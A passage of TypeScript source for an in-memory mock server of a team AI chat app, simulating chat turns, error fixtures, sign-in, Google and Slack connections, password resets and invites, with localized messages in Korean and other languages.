      pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset, text: piece } })
      await sleep(slow ? 150 : 15)
    }
    assistant.status = this.stopped.has(turnId) ? 'stopped' : /error/i.test(prompt) ? 'error' : 'done'
    // "cut-update": a server update cut the answer off (server/src/chat/restart-resume.ts): its text stays, the error
    // says why, and Message.cutOff makes it a neutral note with 이어서 하기
    if (assistant.status === 'done' && /cut-update/i.test(prompt)) {
      assistant.status = 'error'
      assistant.cutOff = 'update'
      assistant.error = { code: 'unavailable', message: CHAT_ERROR_MESSAGES.updating.ko, params: { reason: 'updating' } }
    }
    // like server/src/chat/turn.ts at a per-answer limit: 'done', not an error, with the reason
    if (assistant.status === 'done' && capped) assistant.stopReason = capped
    if (cut) assistant.steps = assistant.steps.map((x) => (x.id === cut.id ? { ...x, status: 'error' as const, endedAt: now(), ...(assistant.stopReason ? { paused: true as const } : assistant.status === 'stopped' ? { stopped: true as const } : {}) } : x))
    // like a fresh engine session (Codex every turn, an edit): history before this message past 40,000 characters
    // reaches the AI only in part (server/src/chat/prompt.ts historyWindow)
    let earlier = 0
    const asked = this.messages.find((m) => m.id === assistant.parentId)
    for (let cur = asked ? this.messages.find((m) => m.id === asked.parentId) : undefined; cur; cur = this.messages.find((m) => m.id === cur!.parentId)) earlier += cur.content.length + 'Assistant: '.length
    if (assistant.status !== 'error' && earlier > 40_000) assistant.historyTrimmed = true
    if (assistant.status === 'error' && !assistant.cutOff) {
      assistant.error = { code: 'engine_unavailable', message: ERROR_MESSAGES.engine_unavailable.ko }
      // Stored chat-error fixtures, delivered through both message.done and listMessages.
      const fixture = /^(legacy )?error:(\w+)\n/.exec(prompt)
      if (fixture && Object.hasOwn(CHAT_ERROR_MESSAGES, fixture[2]!)) {
        const reason = fixture[2] as ChatErrorReason
        const text = CHAT_ERROR_MESSAGES[reason]
        assistant.error = { code: text.code, message: text.ko, ...(fixture[1] ? {} : { params: { reason } }) }
        // the team's AI account at its provider's limit until a known time (server/src/chat/turn.ts limitError): 2 days on
        if (reason === 'usage_used_up' && /\buntil\b/.test(prompt) && assistant.error.params) assistant.error.params.until = new Date(Date.now() + 2 * 86_400_000).toISOString()
      } else if (fixture?.[2] === 'unknown') assistant.error.message = 'Unknown upstream failure'
      else if (fixture?.[2] === 'future') assistant.error.params = { reason: 'future_failure' }
      // the monthly limit used up (server/src/admin/budgets.ts budgetBlock): when it resets, 00:00 KST on Dec 1
      else if (fixture?.[2] === 'budget') assistant.error = { code: 'budget_exceeded', message: '이번 달 AI 사용 한도를 다 썼어요. 12월 1일 0시부터 다시 쓸 수 있어요.', params: { resetsAt: '2026-11-30T15:00:00.000Z', own: true } }
    }
    if (/sources/i.test(prompt)) {
      // like server/src/files/sources.ts: what the answer read or saw passages of, a sub-agent's read marked; one file
      // nobody can open (secret/) only counts
      const list: MessageSourceFile[] = [
        { path: 'docs/sources/report.pdf', name: 'report.pdf', locs: [{ kind: 'page', page: 4 }, { kind: 'page', page: 5 }], via: ['read', 'search'] },
        { path: 'docs/sources/budget.xlsx', name: 'budget.xlsx', locs: [{ kind: 'sheet', sheet: '매출', range: 'A40:C44' }], via: ['search'] },
        { path: 'docs/sources/deck.pptx', name: 'deck.pptx', locs: [{ kind: 'slide', slide: 5 }], via: ['read'], subagent: true },
        { path: 'marketing/plan.md', name: 'plan.md', locs: [], via: ['grep'] },
        { path: 'secret/payroll.csv', name: 'payroll.csv', locs: [], via: ['read'] },
      ]
      this.sources.set(assistant.id, list)
      assistant.sourceCount = list.length
    }
    if (/mine-source/i.test(prompt)) {
      // a read of a note in my own folder (the share of a whole chat asks about it: server/src/chat/share-chat.ts)
      this.putFile(`users/${user.id}/notes/plan.md`, '# My plan\n')
      this.sources.set(assistant.id, [{ path: `users/${user.id}/notes/plan.md`, name: 'plan.md', locs: [], via: ['read'] }])
      assistant.sourceCount = 1
    }
    if (/share files/i.test(prompt)) {
      this.putFile(`users/${user.id}/quotes/acme-quote.md`, '# Acme 견적서\n단가 12,000원\n')
      this.putFile('shared/glossary.md', '# Glossary\n')
    }
    if (/files/i.test(prompt) && !/share files/i.test(prompt)) {
      this.putFile('marketing/report.md', '# Report\n')
      assistant.files = { saved: [{ path: 'marketing/report.md', action: 'create' }], conflicts: [{ path: 'marketing/plan.md', copyPath: 'marketing/plan (충돌 사본 - AI).md' }], rejected: [{ path: 'finance/2026/q3.csv', reason: 'read only' }] }
      pub({ type: 'files.changed', data: { changes: [{ path: 'marketing/report.md', action: 'create', by: null, turnId }] } })
    }
    assistant.usage = { inputTokens: 100, outputTokens: 50, costUsd: 0.001 }
    assistant.model = 'claude-sonnet'
    assistant.engine = 'claude-code'
    const chat = this.chats.find((c) => c.id === chatId)!
    chat.runState = 'idle'
    chat.updatedAt = now()
    // like the server (migration 252): an answer that finished is unseen until the person has the chat on screen; how it
    // ended when not well (Chat.lastOutcome: failed, or paused at a limit)
    chat.unseen = true
    if (assistant.status === 'error') chat.lastOutcome = 'error'
    else if (assistant.status === 'done' && assistant.stopReason) chat.lastOutcome = 'paused'
    else delete chat.lastOutcome
    // a continuation's first new message names it as a new chat's first message does (server chat/runtime.ts)
    if (this.forkUnnamed.delete(chat.id) || !chat.title) chat.title = mockTitle(prompt, chat)
    this.queueRevision++
    pub({ type: 'message.done', data: { chatId, messageId: assistant.id, status: assistant.status, message: this.view(assistant) } })
    // "long answer": like an answer that ran over a minute (server/src/chat/runtime.ts LONG_ANSWER_MS): worth telling
    pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat, ...(/long answer/i.test(prompt) && assistant.status !== 'stopped' ? { notify: 'answer' as const } : {}) } })
    void user
  }

  startTurn(chatId: string, user: User, prompt: string, parentId: string): Message {
    const chat = this.chats.find((c) => c.id === chatId)!
    const turnId = uuidv7()
    const assistant = this.message({ chatId, role: 'assistant', parentId, status: 'streaming', turnId, engine: chat.engine })
    this.activeLeaf.set(chatId, assistant.id)
    if (/queue-hold/.test(prompt)) this.queuePositions.set(chatId, 3)
    chat.runState = this.queuePositions.has(chatId) ? 'queued' : 'running'
    this.queueRevision++
    const gen = this.generation
    // a reset in between abandons the turn (its chat is gone)
    this.runTurn(chatId, user, prompt, assistant).catch((e) => { if (gen === this.generation) console.error('mock turn failed', e) })
    return assistant
  }

  // ---------------- handlers ----------------
  handlers: Partial<Record<ApiName, Handler>> = {
    // like server/src/routes/file-list.ts: always on (no switch); Run now is refused only when the host turned it off; a
    // run "ends" at the next status read
    fileListStatus: () => {
      const s = this.fileList
      if (s.running) this.fileList = { ...s, running: false, listed: s.listed + s.waiting, waiting: 0, lastRun: { ...s.lastRun!, endedAt: new Date().toISOString(), read: s.waiting, stoppedBy: 'done' } }
      return s
    },
    runFileList: () => {
      if (this.fileList.forcedOff) throw new Fail('conflict', 409, 'forced off', undefined, { reason: 'forced_off' })
      this.fileList = { ...this.fileList, running: true, lastRun: { startedAt: new Date().toISOString(), endedAt: null, trigger: 'now', read: 0, stoppedBy: null } }
      return this.fileList
    },
    oftenAsked: (c) => {
      if (!this.settings.oftenAsked) return { scope: 'none', items: [] }
      const shown = (xs: string[] | undefined) => (xs && xs.length >= 3 ? xs.slice(0, 10) : [])
      const mine = this.groups.filter((g) => c.user.groupIds.includes(g.id) || g.memberIds.includes(c.user.id)).sort((a, b) => a.name.localeCompare(b.name))
      const lists = mine.map((g) => ({ g, items: shown(this.oftenAsked.groups[g.id]) })).filter((x) => x.items.length)
      if (lists.length === 1) return { scope: 'group', group: lists[0]!.g.name, items: lists[0]!.items }
      if (lists.length > 1) {
        const out: string[] = []
        for (let i = 0; out.length < 10 && lists.some((l) => i < l.items.length); i++) for (const l of lists) { const t = l.items[i]; if (t && !out.includes(t) && out.length < 10) out.push(t) }
        return { scope: 'groups', items: out }
      }
      const team = shown(this.oftenAsked.team)
      return team.length ? { scope: 'team', items: team } : { scope: 'none', items: [] }
    },
    // like server/src/skills/popular.ts: only skills the caller can read now, with their title
    popularSkills: (c) => ({ items: this.popular.flatMap((p) => { const s = this.skillsFor(c.user).find((x) => x.path === p.path && !x.personal); return s ? [{ ...s, uses: p.uses, users: p.users }] : [] }), days: 30 }),
    listSkillIssues: () => ({ items: [] }),
    // the "/" menu, the Skills page and the owner's checklist on the home screen: like the server, the skills the caller
    // can read (none in the seed; POST /__test/skills adds some)
    listSkills: (c) => {
      const items = this.skillsFor(c.user, c.query.shadowed === '1', { projectId: c.query.projectId, projects: c.query.projects === '1' })
      // the Skills page: Edit or Suggest edit per shared skill, by the server's one rule (skillCanChange here)
      return { items: c.query.shadowed === '1' ? items.map((x) => (x.personal ? x : { ...x, mayChange: this.skillCanChange(c.user, x.path) })) : items }
    },
    // "옮기기" (server/src/skills/move.ts): the levels with counts, then the move as seen
    skillMoveOptions: (c) => this.skillMoveOptions(c.user, c.query.path),
    moveSkill: (c) => {
      const o = this.skillMoveOptions(c.user, c.body.path)
      const t = o.targets.find((x) => JSON.stringify(x.to) === JSON.stringify(c.body.to))
      if (!t || t.blocked) fail('conflict', 409, t?.blocked ?? 'not there')
      if (t!.token !== c.body.token) fail('conflict', 409, '카드를 보여 준 뒤 스킬 파일이 바뀌어서 옮기지 않았어요. 다시 확인해 주세요.')
      const entry = this.moveSkillFiles(o.path, this.levelRoot(c.user, t!.to)!)
      return { path: entry, name: o.name, from: o.from.label, to: t!.label }
    },
    health: () => ({ ok: true, version: this.serverVersion, schema: { applied: 2, readerLevel: 1 }, uptimeSec: 1, time: now() }),
    // googleSignIn: like server/src/routes/auth.ts, a team that is set up whose Google client returns to this address
    // googleSignUp: before setup, the same client (server/src/auth/google-signup.ts withSetupGoogle)
    setupStatus: () => ({ needed: this.setupNeeded, teamName: this.setupNeeded ? null : this.settings.teamName, defaultLocale: this.settings.defaultLocale, ...(!this.setupNeeded && this.googleLogin.client === 'here' ? { googleSignIn: true as const } : {}), ...(this.setupNeeded && this.googleLogin.client === 'here' ? { googleSignUp: true as const } : {}) }),
    // Start with Google: the setup token as the setup checks it, then Google (server/src/auth/google-signup.ts)
    startGoogleSetup: (c) => {
      if (!this.setupNeeded) fail('conflict', 409)
      if (c.body.setupToken !== 'setup-token-0123456789') fail('forbidden', 403, 'wrong setup token')
      const site = typeof c.body.site === 'string' ? normalizeWebsite(c.body.site) : null
      const next = typeof c.body.next === 'string' && c.body.next.startsWith('/') && !c.body.next.startsWith('//') ? c.body.next : null
      return this.googleStart(c.req, 'setup', null, next, { kind: 'setup', teamName: c.body.teamName, locale: c.body.locale, timeZone: c.body.timeZone ?? null, site })
    },
    setup: (c) => {
      if (!this.setupNeeded) fail('conflict', 409)
      if (c.body.setupToken !== 'setup-token-0123456789') fail('forbidden', 403, 'wrong setup token')
      this.setupNeeded = false
      this.settings.teamName = c.body.teamName
      this.settings.defaultLocale = c.body.locale
      // like the server: the browser's time zone becomes the team's
      if (typeof c.body.timeZone === 'string') this.settings.timeZone = c.body.timeZone
      const u = this.addUser({ id: c.body.owner.username.toLowerCase().replace(/[^a-z0-9_-]/g, ''), username: c.body.owner.username, name: c.body.owner.name, role: 'owner', groupIds: [] }, c.body.owner.password)
      this.files.set('users', { type: 'folder', mtime: now() })
      // like the server (onboarding/welcome.ts startWelcomeAtSetup): the owner's welcome steps start now, with the link's
      // website, so the desktop app resumes them
      const at = now()
      const site = typeof c.body.site === 'string' ? normalizeWebsite(c.body.site) : null
      this.welcome ??= this.welcomeSaved({ startedAt: at, updatedAt: at, teamType: null, steps: { profile: null, result: null, skills: null, files: null, tools: null, invite: null }, resultChatId: null, inviteShownAt: null, site, dismissedAt: null, finishedAt: null }, at)
      return { status: 201, cookie: this.startSession(u), body: { me: this.me(u, '') } }
    },
    login: (c) => {
      const u = this.users.find((x) => x.username === c.body.username)
      // like the server: before sign-in, the page's language header, else the team default
      const loc = Locale.safeParse(c.req.headers.get(LOCALE_HEADER)).data ?? this.settings.defaultLocale
      const wrong = { ko: '아이디나 비밀번호가 맞지 않아요.', en: 'Wrong username or password.', id: 'Nama pengguna atau kata sandi salah.', ja: 'ユーザー名またはパスワードが正しくありません。', es: 'El nombre de usuario o la contraseña son incorrectos.', zh: '用户名或密码不正确。' }[loc]
      if (!u || this.passwords.get(u.username) !== c.body.password) fail('unauthorized', 401, wrong)
      // like the server: a switched-off account with its right password hears the truth (who can switch it back on)
      if (u!.status !== 'active') fail('unauthorized', 401, (u!.role === 'guest'
        ? { ko: '이 계정은 꺼져 있어요. 초대한 사람에게 물어봐 주세요.', en: 'This account was turned off. Ask the person who invited you.', id: 'Akun ini sudah dimatikan. Tanyakan kepada orang yang mengundang Anda.', ja: 'このアカウントはオフになっています。招待した人に聞いてください。', es: 'Esta cuenta se desactivó. Pregunte a la persona que le invitó.', zh: '此账号已被关闭。请询问邀请你的人。' }
        : { ko: '이 계정은 꺼져 있어요. 팀장이나 관리자에게 물어봐 주세요.', en: 'This account was turned off. Ask the team owner or an admin.', id: 'Akun ini sudah dimatikan. Tanyakan kepada owner tim atau admin.', ja: 'このアカウントはオフになっています。チームのオーナーか管理者に聞いてください。', es: 'Esta cuenta se desactivó. Pregunte al propietario del equipo o a un administrador.', zh: '此账号已被关闭。请询问团队所有者或管理员。' })[loc], undefined, { reason: 'account_off' })
      if (u!.mustChangePassword) this.tempLogins.add(u!.id)
      else this.tempLogins.delete(u!.id)
      u!.lastSeenAt = now()
      return { cookie: this.startSession(u!), body: { me: this.me(u!, '') } }
    },
    logout: () => ({ cookie: `${DEV_SESSION_COOKIE}=; Path=/; Max-Age=0`, body: undefined }),
    // "Continue in the Mac app" (server/src/auth/app-signin.ts): a code per person (the earlier one goes), 3 minutes, once
    appSignIn: (c) => {
      for (const [k, v] of this.appCodes) if (v.userId === c.user.id) this.appCodes.delete(k)
      const code = (uuidv7() + uuidv7()).replace(/-/g, '').slice(0, 43)
      const until = Date.now() + 3 * 60_000
      this.appCodes.set(code, { userId: c.user.id, until, challenge: c.body?.challenge ?? null })
      return { code, expiresAt: new Date(until).toISOString() }
    },
    redeemAppSignIn: (c) => {
      const a = this.appCodes.get(c.body.code)
      // like the server: never in place of another person's sign-in, and the code stays unspent
      if (a && a.until > Date.now() && c.user && c.user.id !== a.userId) fail('conflict', 409, 'This app is signed in as someone else on this team. Sign out first, then press the button in your browser again.', undefined, { reason: 'signed_in_as_other' })
      this.appCodes.delete(c.body.code)
      // a code the app asked for (/connect-app): only with that app's secret (PKCE S256)
      const proof = c.body.verifier ? createHash('sha256').update(c.body.verifier).digest('base64url') : null
      const u = a && a.until > Date.now() && proof === a.challenge ? this.users.find((x) => x.id === a.userId && x.status === 'active') : undefined
      if (!u) fail('gone', 410, 'This link has expired. Press the button in your browser again, or sign in with your password.')
      return { cookie: this.startSession(u!), body: { me: this.me(u!, '') } }
    },
    // Sign in with Google (server/src/auth/google-login.ts): connect with the current password from a cookie session,
    // then sign in with it; Google's page is the spec's (google-login.spec.ts), it comes back to googleReturn
    startGoogleSignIn: (c) => this.googleStart(c.req, 'signin', null, typeof c.body.next === 'string' && c.body.next.startsWith('/') && !c.body.next.startsWith('//') && !c.body.next.includes('\\') ? c.body.next : null),
    myGoogle: (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      const a = this.googleLogin.linked.get(c.user.id)
      return { available: this.googleLogin.client === 'here', account: a ? { email: a.email, connectedAt: a.connectedAt, lastUsedAt: a.lastUsedAt } : null }
    },
    connectGoogle: (c) => {
      const loc = this.localeOf(c.req)
      if (c.user.role === 'guest') fail('forbidden', 403, serverMsg('googleGuest', loc))
      if (this.googleLogin.client !== 'here') fail('unavailable', 503, serverMsg('googleSignInOff', loc))
      if (this.passwords.get(c.user.username) !== c.body.password) fail('forbidden', 403, serverMsg('wrongPassword', loc), { 'body.password': 'wrong password' })
      return this.googleStart(c.req, 'connect', { userId: c.user.id, session: this.sessionTokenOf(c.req) }, null)
    },
    disconnectGoogle: (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      this.googleLogin.linked.delete(c.user.id)
    },
    me: (c) => this.me(c.user, ''),
    // team chat rooms and the people directory (the sidebar and the phone's 대화 tab read them on every page): like a
    // server whose people are in no room yet, and the active people by name only (server/src/routes/people.ts)
    // a guest: their one room and their DMs only (server/src/auth/guests.ts)
    // a guest never renames a room (server/src/rooms/store.ts mayRename): canRename false for them
    listRooms: (c) => ({ items: c.user.role === 'guest' ? this.rooms.filter((r) => r.kind === 'dm' || ((g) => !!g && this.guestPlacesOf(g).some((pl) => pl.id === r.id))(this.guests.get(c.user.id))).map((r) => ({ ...r, canRename: false })) : this.rooms, alerts: { threadReplies: this.notifyPrefs.roomThreadReplies, quietHours: this.notifyPrefs.quietHours, timeZone: 'Asia/Seoul', messagePreview: this.notifyPrefs.messagePreview } }),
    // Slack (docs/SLACK.md): a team that uses Slack, nobody linked yet, "Sign in with Slack" not set up: Settings › 앱
    // 커넥터 shows the Slack line with how to get a link; Admin › Connected apps › Slack shows a connected app. POST
    // /__test/slack changes any of it (Add to Slack offered, added through the hosting service, removed in Slack, linked)
    mySlack: () => ({ available: true, workspace: 'Acme', link: null, signIn: false, emailSetByOther: false, read: false, ...this.slackOver.mine }),
    // "슬랙에 보내기" (server/src/integrations/slack/send.ts): two channels, and a card sent (nothing about access to warn)
    slackChannels: () => ({ items: [{ id: 'C0GENERAL', name: 'general', private: false }, { id: 'C0POSTER', name: '12월-포스터', private: false }] }),
    sendToSlack: () => ({ status: 'sent' as const }),
    slackAdmin: () => ({
      mode: 'own', official: false, enabled: true, tokens: true, workspace: { teamId: 'T0ACME', name: 'Acme', url: 'https://acme.slack.com' }, botName: 'trina', appId: 'A0ACME',
      state: 'connected', lastError: null, linkOrigin: 'http://127.0.0.1', linked: 0, manifest: '{}', createUrl: 'https://api.slack.com/apps?new_app=1',
      signIn: false, redirectUrl: null, readScopes: null, missingScopes: [], ...this.slackOver.admin,
    }),
    // a guest sees only the people of their place, and a guest only those of theirs (reachFilter); Person.guest tags them
    listPeople: (c) => {
      const mine = c.user.role === 'guest' ? this.guestPeers(c.user.id) : null
      const reach = (u: User) => (mine ? mine.has(u.id) : u.role !== 'guest' || this.guestPeers(u.id).has(c.user.id))
      return { people: this.users.filter((u) => u.status === 'active' && reach(u)).map((u) => ({ id: u.id, name: u.name, ...(u.role === 'guest' ? { guest: true, ...((l) => (l.length ? { guestPlaces: l } : {}))(this.personGuestPlaces(u, c.user.id)) } : {}), ...((st) => (st ? { statusMessage: st } : {}))(this.liveStatus(u.id)) })) }
    },
    // my status message (server/src/routes/people.ts): the server's rules; my windows and the team read again
    setMyStatus: (c) => {
      this.setStatus(c.user.id, c.body, c.user.localeChoice ?? this.settings.defaultLocale)
      this.publish(MY_PROFILE_CHANGED)
      return this.myStatus(c.user.id)!
    },
    clearMyStatus: (c) => {
      if (this.statuses.delete(c.user.id)) this.publish(MY_PROFILE_CHANGED)
    },
    // set myself away (server/src/routes/people.ts): kept in my prefs; the team's dot is what /__test/presence says here
    setMyAway: (c) => {
      const u = c.user as User & { prefs?: Me['user']['prefs'] }
      const next: Record<string, unknown> = { ...u.prefs }
      if (c.body.away) next.away = true
      else delete next.away
      u.prefs = next as Me['user']['prefs']
      return { away: !!c.body.away }
    },
    updateMe: (c) => {
      const u = c.user as User & { prefs?: Me['user']['prefs'] }
      // like the server: a changed e-mail (a sign-in name) needs the password again
      if (c.body.email !== undefined && c.body.email !== (u.email ?? null)) {
        if (c.body.password === undefined && c.body.reauthFlow === undefined) fail('validation', 400, 'password required', { 'body.password': 'required' })
        if (c.body.password !== undefined && c.body.password !== this.passwords.get(u.username)) fail('forbidden', 403, serverMsg('wrongPassword', this.localeOf(c.req)), { 'body.password': 'wrong password' })
      }
      if (c.body.name) u.name = c.body.name
      if (c.body.locale !== undefined) u.localeChoice = c.body.locale
      this.syncLocales()
      if (c.body.locale !== undefined) this.publish(LOCALE_CHANGED)
      if (c.body.email !== undefined) u.email = c.body.email
      if (c.body.prefs) {
        const next: Record<string, unknown> = { ...u.prefs, ...c.body.prefs }
        if (!this.canChoose(u)) { delete next.engine; delete next.model }
        for (const [k, v] of Object.entries(next)) if (v === undefined || v === null) delete next[k]
        u.prefs = next as Me['user']['prefs']
      }
      return this.me(u, '')
    },
    changePassword: (c) => {
      // like the server: no current password only right after signing in with a temporary one
      if (c.body.currentPassword === undefined) {
        if (!(c.user.mustChangePassword && this.tempLogins.has(c.user.id))) fail('validation', 400, 'current password required')
      } else if (this.passwords.get(c.user.username) !== c.body.currentPassword) fail('forbidden', 403, 'wrong password')
      this.passwords.set(c.user.username, c.body.newPassword)
      c.user.mustChangePassword = false
      this.tempLogins.delete(c.user.id)
      return { ok: true }
    },
    // Settings > Usage: made-up numbers for whoever is signed in (the real server reads only the caller's own turns,
    // tests/unit/a-my-usage.test.ts); the owner has a monthly limit of their own and a group's daily one
    // like server/src/routes/auth.ts PUT /api/me/web-access: on needs the team and the current risk sentence's version
    setMyWebAccess: (c) => {
      if (c.body.on) {
        if (!this.webTeam()) fail('conflict', 409, 'The team does not allow this.', undefined, { reason: 'web_allow_all_off' })
        if (c.body.acceptWarning !== WEB_ALLOW_ALL_WARNING_VERSION) fail('conflict', 409, 'Accept the warning first.', undefined, { reason: 'web_allow_all_warning' })
        this.webAccess.add(c.user.id)
      } else this.webAccess.delete(c.user.id)
      this.publish(WEB_ACCESS_CHANGED)
      return { allowAll: this.webAccess.has(c.user.id) }
    },
    // like server/src/routes/chrome.ts: the person's own links only; pair needs a signed-in member (a guest: 403)
    chromeLinks: (c) => ({ links: this.chromeLinks.get(c.user.id) ?? [], allProfiles: { on: this.chromeAllProfiles.has(c.user.id), offered: true } }),
    chromeSetAllProfiles: (c) => {
      if (c.body.on) this.chromeAllProfiles.add(c.user.id)
      else this.chromeAllProfiles.delete(c.user.id)
      return { on: c.body.on, offered: true }
    },
    chromeUnlink: (c) => {
      const mine = this.chromeLinks.get(c.user.id) ?? []
      if (!mine.some((l) => l.id === c.params.id)) fail('not_found', 404, 'Not found')
      this.chromeLinks.set(c.user.id, mine.filter((l) => l.id !== c.params.id))
      return undefined
    },
    chromeUpdateLink: (c) => {
      const mine = this.chromeLinks.get(c.user.id) ?? []
      const l = mine.find((x) => x.id === c.params.id)
      if (!l) fail('not_found', 404, 'Not found')
      if (c.body.label !== undefined) l!.label = c.body.label
      if (c.body.onlyListed !== undefined) { l!.onlyListed = c.body.onlyListed; if (c.body.onlyListed) l!.allSites = false }
      if (c.body.allSites !== undefined) { l!.allSites = c.body.allSites; if (c.body.allSites) l!.onlyListed = false }
      if (c.body.addSite && !l!.sites.includes(c.body.addSite)) l!.sites = [...l!.sites, c.body.addSite].sort()
      if (c.body.removeSite) l!.sites = l!.sites.filter((x) => x !== c.body.removeSite)
      if (c.body.history !== undefined) l!.history = c.body.history
      return l
    },
    // like server/src/routes/chrome.ts: only the person it is for, while open; another's, answered or expired: 404
    browserAsk: (c) => {
      const a = this.browserAsks.get(c.params.id)
      if (!a || a.userId !== c.user.id || a.decision || Date.parse(a.view.expiresAt) < Date.now()) fail('not_found', 404, 'Not found')
      return a!.view
    },
    browserAskDecide: (c) => {
      const a = this.browserAsks.get(c.params.id)
      if (!a || a.userId !== c.user.id || a.decision || Date.parse(a.view.expiresAt) < Date.now()) fail('not_found', 404, 'Not found')
      a!.decision = c.body.decision
      return undefined
    },
    resumeRemoteConnectorBrowser: (c) => {
      this.browserResumed.push(c.params.id)
      return undefined
    },
    chromePair: (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403, 'Not for guests')
      const code = crypto.randomUUID().replace(/-/g, '').padEnd(43, 'A').slice(0, 43)
      this.chromeCodes.push({ userId: c.user.id, challenge: c.body.challenge, code })
      return { code, expiresAt: new Date(Date.now() + 5 * 60_000).toISOString() }
    },
    myUsage: (c) => {
      const mine = c.user.id === 'olga'
      const end = new Date(Date.now() + 5 * 86400_000).toISOString()
      return {
        period: c.query.period ?? 'month', from: now(), to: now(),
        totals: mine ? { turns: 12, inputTokens: 12000, outputTokens: 3400, costUsd: 0.42 } : { turns: 3, inputTokens: 2000, outputTokens: 700, costUsd: 0.05 },
        byModel: mine
          ? [{ key: 'claude-code:sonnet', engine: 'claude-code', model: 'sonnet', turns: 9, inputTokens: 9000, outputTokens: 2600, costUsd: 0.3 }, { key: 'codex:', engine: 'codex', model: null, turns: 3, inputTokens: 3000, outputTokens: 800, costUsd: 0.12 }]
          : [{ key: 'claude-code:sonnet', engine: 'claude-code', model: 'sonnet', turns: 3, inputTokens: 2000, outputTokens: 700, costUsd: 0.05 }],
        limits: mine
          ? [{ scope: 'you', name: null, period: 'month', usedPct: 42, action: 'block', exceeded: false, resetsAt: end }, { scope: 'group', name: 'Design', period: 'day', usedPct: 12.5, action: 'warn', exceeded: false, resetsAt: end }]
          : [],
      }
    },
    mySessions: () => ({ items: [{ id: '0192f0a0-0000-7000-8000-000000000000', client: 'web', userAgent: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36', createdAt: now(), lastSeenAt: now(), expiresAt: now(), current: true }] }),
    // a reset link (server/src/auth/password-reset.ts): whose account while unused; a new password ends every other session
    // of that person and signs in here
    passwordResetInfo: (c) => {
      const l = this.resetLinks.get(c.params.token!) ?? fail('not_found', 404)
      const u = this.users.find((x) => x.id === l.userId)
      // used, expired or its person gone: nothing about the account
      if (!u || l.usedAt || Date.parse(l.expiresAt) <= Date.now()) return { valid: false, username: null, name: null, expiresAt: null }
      return { valid: true, username: u.username, name: u.name, expiresAt: l.expiresAt }
    },
    completePasswordReset: (c) => {
      const l = this.resetLinks.get(c.params.token!)
      if (!l || l.usedAt || Date.parse(l.expiresAt) <= Date.now()) fail('gone', 410)
      const u = this.users.find((x) => x.id === l!.userId) ?? fail('not_found', 404)
      this.passwords.set(u.username, c.body.newPassword)
      u.mustChangePassword = false
      this.tempLogins.delete(u.id)
      l!.usedAt = now()
      for (const [token, id] of this.sessions) if (id === u.id) this.sessions.delete(token)
      // like the server: a completed reset link disconnects Google too
      this.googleLogin.linked.delete(u.id)
      u.lastSeenAt = now()
      return { cookie: this.startSession(u), body: { me: this.me(u, '') } }
    },
    // account deletion requests (server/src/auth/deletion-requests.ts): the owner cannot ask; asking again changes nothing
    myDeletionRequest: (c) => this.deletionOf(c.user),
    requestAccountDeletion: (c) => {
      if (c.user.role === 'owner') fail('conflict', 409)
      if (c.body.password !== this.passwords.get(c.user.username)) fail('forbidden', 403, 'Wrong password.', { 'body.password': 'wrong password' })
      if (!this.deletionRequests.has(c.user.id)) this.deletionRequests.set(c.user.id, now())
      return this.deletionOf(c.user)
    },
    cancelAccountDeletion: (c) => {
      this.deletionRequests.delete(c.user.id)
      return this.deletionOf(c.user)
    },
    inviteInfo: (c) => {
      const i = this.invites.find((x) => x.token === c.params.token)
      if (!i) fail('not_found', 404)
      // a guest invite names its place (InviteInfo.guestPlace)
      const place = (i as { guestPlace?: { kind: 'room' | 'project'; id: string } }).guestPlace
      const named = place ? this.guestPlaceNamed(place) : null
      // why it does not work (InviteInfo.reason), as POST /__test/invite-reason sets it; used = used
      const reason = (i as { deadReason?: string }).deadReason ?? (i!.usedAt ? 'used' : undefined)
      if (reason) return { teamName: this.settings.teamName, role: i!.role, expiresAt: i!.expiresAt, valid: false, reason: reason as 'used', inviterName: null }
      // a guest link while the guests are full keeps its inviter (guest walkthrough M3)
      const guestsFull = i!.role === 'guest' && this.guestCap !== null && this.users.filter((u) => u.role === 'guest' && u.status === 'active').length >= this.guestCap
      // Join with Google: not for a guest invite, and only where the Google client returns (server/src/auth/google-signup.ts)
      const google = i!.role !== 'guest' && this.googleLogin.client === 'here'
      // the invite's language: its maker's own, else the team's (server/src/auth/accounts.ts inviteInfo)
      const locale = i!.usedAt ? null : (this.users.find((u) => u.id === i!.createdBy?.id)?.localeChoice ?? this.settings.defaultLocale)
      return { teamName: this.settings.teamName, role: i!.role, expiresAt: i!.expiresAt, valid: !i!.usedAt, ...(locale ? { locale } : {}), ...(guestsFull ? { full: true } : {}), ...(google ? { googleSignUp: true as const } : {}), ...(i!.leadFor ? { lead: true } : {}), ...(i!.role === 'guest' ? { inviterName: i!.createdBy?.name ?? null } : {}), ...(named ? { guestPlace: { kind: named.kind, name: named.name } } : {}), ...(named && (i as { guestName?: string }).guestName ? { guestName: (i as { guestName?: string }).guestName } : {}) }
    },
    acceptInvite: (c) => {
      const i = this.invites.find((x) => x.token === c.params.token && !x.usedAt)
      if (!i) fail('gone', 410)
      // a reason set after the page was opened (its maker lost access meanwhile): 410 with it, like the server
      const late = (i as { lateReason?: string }).lateReason
      if (late) { (i as { deadReason?: string }).deadReason = late; throw new Fail('gone', 410, 'This link no longer works.', undefined, { reason: late }) }
      if (i!.role === 'guest') this.assertGuestFree()
      const u = this.addUser({ id: c.body.username.toLowerCase(), username: c.body.username, name: c.body.name, role: i!.role, groupIds: i!.groupIds, localeChoice: c.body.locale ?? null }, c.body.password)
      i!.usedAt = now()
      i!.usedBy = { id: u.id, name: u.name }
      // a guest: their one place (a project: a person rule on its folder, as the members dialog writes it)
      const gi = i as typeof i & { guestPlace?: { kind: 'room' | 'project'; id: string }; guestAi?: GuestAiChoice }
      if (gi.role === 'guest' && gi.guestPlace) this.makeGuest(u, gi.guestPlace, gi.guestAi ?? { mode: 'none' }, gi.createdBy?.id ?? null)
      u.lastSeenAt = now()
      // a lead link (팀장 넘기기): the owner who flagged it gets the card, an Inbox notice and the realtime notice
      if (i!.leadFor && i!.leadBy) {
        const at = now()
        this.handover.card = { inviteId: i!.id, leadFor: i!.leadFor, userId: u.id, joinedAt: at, dismissed: false, by: i!.leadBy }
